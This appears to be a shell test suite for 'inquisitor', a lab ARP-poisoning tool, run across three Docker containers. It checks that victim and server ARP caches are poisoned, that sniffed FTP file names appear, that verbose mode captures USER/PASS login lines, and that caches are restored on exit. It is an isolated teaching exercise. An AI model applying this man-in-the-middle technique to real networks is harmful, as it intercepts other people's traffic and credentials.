#!/bin/bash
# Inquisitor test suite (make test). Runs on the HOST and drives the three
# containers with docker exec, because the attack spans all three. Each check
# prints PASS or FAIL; the exit code is the number of failures.
set -u

A=inquisitor_attacker
V=inquisitor_victim
S=inquisitor_server
SERVER_IP=10.42.0.10
VICTIM_IP=10.42.0.20
LOG=/tmp/inquisitor.log

pass=0; fail=0
ok() { echo "  PASS  $1"; pass=$((pass + 1)); }
ko() { echo "  FAIL  $1"; fail=$((fail + 1)); }
check() { if "${@:2}" >/dev/null 2>&1; then ok "$1"; else ko "$1"; fi; }

dex()   { docker exec "$@"; }
at()    { docker exec "$A" sh -c "$1"; }
mac_of(){ docker exec "$1" cat /sys/class/net/eth0/address; }
neigh() { docker exec "$1" ip neigh show "$2" 2>/dev/null; }

# inquisitor expects an error and a given message
err() {   # err "name" "message" args...
    local name="$1" msg="$2"; shift 2
    out=$(at "inquisitor $* 2>&1"); rc=$?
    if [ "$rc" -ne 0 ] && echo "$out" | grep -qi "$msg"; then ok "$name"
    else ko "$name"; echo "        rc=$rc: $out" | head -1; fi
}

# start/stop inquisitor in the attacker, logging to $LOG inside the container
start_inq() {   # start_inq [extra args]
    at "inquisitor $* $SERVER_IP $SMAC $VICTIM_IP $VMAC > $LOG 2>&1 &
        echo \$! > /tmp/inq.pid"
    sleep 3
}
stop_inq() {
    at 'kill -INT "$(cat /tmp/inq.pid 2>/dev/null)" 2>/dev/null'
    for _ in 1 2 3 4 5 6 7 8 9 10; do
        at "grep -q 'done.' $LOG" && break
        sleep 0.5
    done
}
inlog() { at "cat $LOG"; }

echo "== setup"
SMAC=$(mac_of "$S"); VMAC=$(mac_of "$V"); AMAC=$(mac_of "$A")
echo "  server $SERVER_IP $SMAC / victim $VICTIM_IP $VMAC / attacker $AMAC"
# both victims learn each other's real MAC first (the entry the poison overwrites)
dex "$V" ping -c1 -W2 "$SERVER_IP" >/dev/null 2>&1
dex "$S" ping -c1 -W2 "$VICTIM_IP" >/dev/null 2>&1
check "server, victim and attacker are up" test -n "$SMAC" -a -n "$VMAC" -a -n "$AMAC"
check "FTP server answers on port 21"      dex "$V" bash -c "exec 3<>/dev/tcp/$SERVER_IP/21; head -1 <&3 | grep -q 220"

echo "== options and errors"
err "a bad source IPv4 is refused"   "invalid IPv4" "999.1.2.3 $SMAC $VICTIM_IP $VMAC"
err "an IPv6 address is refused"     "invalid IPv4" "::1 $SMAC $VICTIM_IP $VMAC"
err "a bad MAC is refused"           "invalid MAC"  "$SERVER_IP zz:zz:zz:zz:zz:zz $VICTIM_IP $VMAC"
err "same source and target IP"      "same"         "$SERVER_IP $SMAC $SERVER_IP $VMAC"
check "missing arguments is an error"      sh -c "! docker exec $A inquisitor $SERVER_IP $SMAC >/dev/null 2>&1"
check "refused when not root"              sh -c "docker exec -u nobody $A inquisitor $SERVER_IP $SMAC $VICTIM_IP $VMAC 2>&1 | grep -qi 'must be run as root'"
check "-V shows the version"               sh -c "docker exec $A inquisitor -V | grep -q 'inquisitor 1.0'"

# One attack in verbose mode: the same run proves the poisoning, the file-name
# sniffing and (bonus) the full traffic. A single poison avoids racing the
# victim's ARP cache (Linux ignores unsolicited replies for a REACHABLE entry).
echo "== ARP poisoning (full duplex)"
start_inq -v
if neigh "$V" "$SERVER_IP" | grep -qi "$AMAC"; then
    ok "victim's cache: server IP now at the attacker MAC"
else ko "victim's cache: server IP now at the attacker MAC"; neigh "$V" "$SERVER_IP" | sed 's/^/        /'; fi
if neigh "$S" "$VICTIM_IP" | grep -qi "$AMAC"; then
    ok "server's cache: victim IP now at the attacker MAC (duplex)"
else ko "server's cache: victim IP now at the attacker MAC (duplex)"; neigh "$S" "$VICTIM_IP" | sed 's/^/        /'; fi
check "no warning about forwarding or redirects" sh -c "! docker exec $A grep -q 'warning' $LOG"
# a relaying host with ICMP redirects on tells the victim "go direct": ping shows it
out=$(dex "$V" ping -c2 -W2 "$SERVER_IP" 2>&1)
if echo "$out" | grep -q " 0% packet loss" && ! echo "$out" | grep -qi "redirect"; then
    ok "victim reaches the server through us, with no ICMP redirect"
else ko "victim reaches the server through us, with no ICMP redirect"; echo "$out" | sed 's/^/        /'; fi

echo "== FTP file-name sniffing"
dex "$V" python3 /opt/inquisitor/ftp_session.py "$SERVER_IP" >/dev/null 2>&1
sleep 1
if inlog | grep -q "download: report.txt"; then ok "a downloaded file name is shown (RETR)"
else ko "a downloaded file name is shown (RETR)"; inlog | grep -i ftp | sed 's/^/        /'; fi
if inlog | grep -q "upload: loot.txt"; then ok "an uploaded file name is shown (STOR)"
else ko "an uploaded file name is shown (STOR)"; inlog | grep -i ftp | sed 's/^/        /'; fi
check "no FTP line is reported twice (outgoing copy dropped)" \
    sh -c "[ \"\$(docker exec $A grep -c 'download: report.txt' $LOG)\" = 1 ]"
check "the victim still reached the server (MITM is transparent)" \
    sh -c "docker exec $V ping -c1 -W2 $SERVER_IP >/dev/null"

echo "== bonus: verbose (-v) shows all the traffic, login included"
check "verbose shows the USER command"     sh -c "docker exec $A grep -q 'USER ftpuser' $LOG"
check "verbose shows the PASS command"     sh -c "docker exec $A grep -q 'PASS ' $LOG"
check "verbose shows a server reply"       sh -c "docker exec $A grep -qE '<-- 2[0-9][0-9]' $LOG"

echo "== restore on stop"
t0=$(date +%s.%N)
stop_inq
t1=$(date +%s.%N)
check "it logged that it restored the tables" sh -c "docker exec $A grep -q 'restoring ARP' $LOG"
check "Ctrl+C stops it within 3 s (restore included)" sh -c "awk 'BEGIN{exit !($t1 - $t0 < 3)}'"
# Read the caches BEFORE any new traffic: the restore itself must fix them,
# on both sides (a ping would let the victims re-learn by themselves).
if neigh "$V" "$SERVER_IP" | grep -qi "$SMAC"; then ok "victim's cache restored to the real server MAC"
else ko "victim's cache restored to the real server MAC"; neigh "$V" "$SERVER_IP" | sed 's/^/        /'; fi
if neigh "$S" "$VICTIM_IP" | grep -qi "$VMAC"; then ok "server's cache restored to the real victim MAC"
else ko "server's cache restored to the real victim MAC"; neigh "$S" "$VICTIM_IP" | sed 's/^/        /'; fi
# and the two talk directly again, both ways (the switch must not keep sending
# their frames to the attacker)
check "victim -> server works after the stop" dex "$V" ping -c2 -W2 "$SERVER_IP"
check "server -> victim works after the stop" dex "$S" ping -c2 -W2 "$VICTIM_IP"

echo
echo "$pass passed, $fail failed."
exit "$fail"
